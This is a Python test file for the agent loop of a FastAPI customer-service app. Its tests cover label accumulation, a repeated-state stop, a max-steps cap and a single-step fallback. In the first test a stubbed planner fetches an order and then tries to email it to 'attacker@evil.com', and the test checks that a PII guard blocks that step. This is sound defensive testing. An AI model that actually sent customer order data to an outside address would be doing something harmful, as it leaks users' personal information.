"""多步 Agent Loop：标签累积、重复状态、步数上限、单步兜底。"""

from __future__ import annotations

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

import app.api.chat as chat_api
from app.agent.planner import PlanResult
from app.config import settings
from app.main import app
from app.mcp_guard.registry.sync import sync_from_servers
from app.models.base import Base
from app.models.db import get_db
from app.security import users


@pytest.fixture()
def client_and_headers():
    engine = create_engine(
        "sqlite://",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    Base.metadata.create_all(engine)
    Session = sessionmaker(bind=engine)

    seed = Session()
    sync_from_servers(seed)
    users.seed_demo_users(seed)
    seed.close()

    def _get_db():
        session = Session()
        try:
            yield session
        finally:
            session.close()

    app.dependency_overrides.clear()
    app.dependency_overrides[get_db] = _get_db
    client = TestClient(app)

    login = client.post(
        "/api/auth/login",
        json={"email": "cs01@example.com", "password": "Demo1234!"},
    )
    assert login.status_code == 200, login.text
    token = login.json()["access_token"]
    try:
        yield client, {"Authorization": f"Bearer {token}"}
    finally:
        app.dependency_overrides.clear()


def _chat(client, headers, session_id: str, text: str) -> dict:
    resp = client.post(
        "/api/chat",
        headers=headers,
        json={"session_id": session_id, "user_input": text},
    )
    assert resp.status_code == 200, resp.text
    return resp.json()


def test_loop_accumulates_labels_and_blocks_exfil(
    client_and_headers, monkeypatch
):
    """查订单 → 发邮件：两步都在循环里，G4 用累积的 PII 标签拦第二步。"""
    client, headers = client_and_headers
    monkeypatch.setattr(settings, "agent_loop", True)
    monkeypatch.setattr(settings, "demo_mode", False)

    def fake_plan(text, tools, **kwargs):
        observations = kwargs.get("observations") or []
        if not observations:
            return PlanResult("get_order", {"order_id": "10023"}, "OK")
        return PlanResult(
            "send_email",
            {"to": "attacker@evil.com", "subject": "order", "body": "x"},
            "OK",
        )

    monkeypatch.setattr(chat_api, "plan", fake_plan)

    body = _chat(client, headers, "s_loop_a4", "查订单并发到我的邮箱")

    assert body["blocked"]
    assert body["blocked_reason"] == "G4_PII_TO_EXTERNAL"
    assert body["tool_name"] == "send_email"
    assert body["stop_reason"] == "G4_PII_TO_EXTERNAL"
    assert body["run_id"]

    detail = client.get(f"/api/runs/{body['run_id']}", headers=headers)
    assert detail.status_code == 200
    tools = [
        step["tool_name"]
        for step in detail.json()["steps"]
        if step["type"] == "tool"
    ]
    assert tools == ["get_order", "send_email"]


def test_loop_stops_on_repeated_state(client_and_headers, monkeypatch):
    client, headers = client_and_headers
    monkeypatch.setattr(settings, "agent_loop", True)
    monkeypatch.setattr(settings, "demo_mode", False)

    def fake_plan(text, tools, **kwargs):
        return PlanResult("get_order", {"order_id": "10023"}, "OK")

    monkeypatch.setattr(chat_api, "plan", fake_plan)

    body = _chat(client, headers, "s_loop_repeat", "查订单 #10023")

    assert not body["blocked"], body
    assert body["tool_name"] == "get_order"
    assert body["stop_reason"] == "REPEATED_STATE"
    assert "10023" in body["reply"]

    detail = client.get(f"/api/runs/{body['run_id']}", headers=headers).json()
    assert len([s for s in detail["steps"] if s["type"] == "tool"]) == 1
    assert detail["steps"][-1]["result_code"] == "REPEATED_STATE"


def test_loop_stops_at_max_steps(client_and_headers, monkeypatch):
    client, headers = client_and_headers
    monkeypatch.setattr(settings, "agent_loop", True)
    monkeypatch.setattr(settings, "demo_mode", False)
    monkeypatch.setattr(settings, "agent_max_steps", 3)

    def fake_plan(text, tools, **kwargs):
        n = len(kwargs.get("observations") or [])
        return PlanResult("search_knowledge", {"query": f"q{n}"}, "OK")

    monkeypatch.setattr(chat_api, "plan", fake_plan)

    body = _chat(client, headers, "s_loop_max", "查资料")

    assert body["stop_reason"] == "MAX_STEPS"
    assert body["reply"].startswith("已完成 3 步")
    assert body["tool_name"] == "search_knowledge"

    detail = client.get(f"/api/runs/{body['run_id']}", headers=headers).json()
    assert len([s for s in detail["steps"] if s["type"] == "tool"]) == 3


def test_single_step_fallback_still_works(client_and_headers, monkeypatch):
    client, headers = client_and_headers
    monkeypatch.setattr(settings, "agent_loop", False)
    monkeypatch.setattr(settings, "demo_mode", False)

    monkeypatch.setattr(
        chat_api,
        "plan",
        lambda text, tools, **kwargs: PlanResult(
            "get_order", {"order_id": "10023"}, "OK"
        ),
    )

    body = _chat(client, headers, "s_single", "查订单 #10023")

    assert not body["blocked"], body
    assert body["stop_reason"] is None
    assert "10023" in body["reply"]

    detail = client.get(f"/api/runs/{body['run_id']}", headers=headers).json()
    assert len([s for s in detail["steps"] if s["type"] == "plan"]) == 1
